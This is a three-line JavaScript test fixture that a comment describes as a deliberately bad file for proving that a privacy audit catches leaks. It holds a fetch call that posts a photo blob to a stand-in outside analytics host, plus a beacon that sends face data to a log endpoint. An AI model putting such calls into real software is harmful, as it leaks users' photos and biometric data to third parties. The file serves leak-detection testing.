// Deliberately bad file used only to prove the audit catches leaks. Never imported anywhere.
fetch('https://analytics.example.com/collect', { method: 'POST', body: photoBlob });
navigator.sendBeacon('/log', JSON.stringify({ faces }));
